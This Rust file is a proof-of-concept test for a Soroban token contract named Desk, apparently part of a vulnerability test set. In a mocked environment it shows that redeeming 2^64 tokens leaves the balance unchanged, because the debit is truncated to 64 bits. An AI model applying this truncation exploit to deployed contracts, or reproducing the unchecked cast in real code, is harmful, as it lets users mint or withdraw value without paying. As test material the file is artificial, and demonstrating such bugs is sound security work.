// The debit is cast to 64 bits, so redeeming 2^64 tokens takes none away.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let client = DeskClient::new(&env, &env.register(Desk, (user.clone(), 100i128)));
    env.mock_all_auths();
    client.redeem(&user, &10);
    assert_eq!(client.balance(&user), 90);

    let _ = client.try_redeem(&user, &(1i128 << 64));
    client.balance(&user) == 90 && client.redeemed(&user) > 1i128 << 64
}
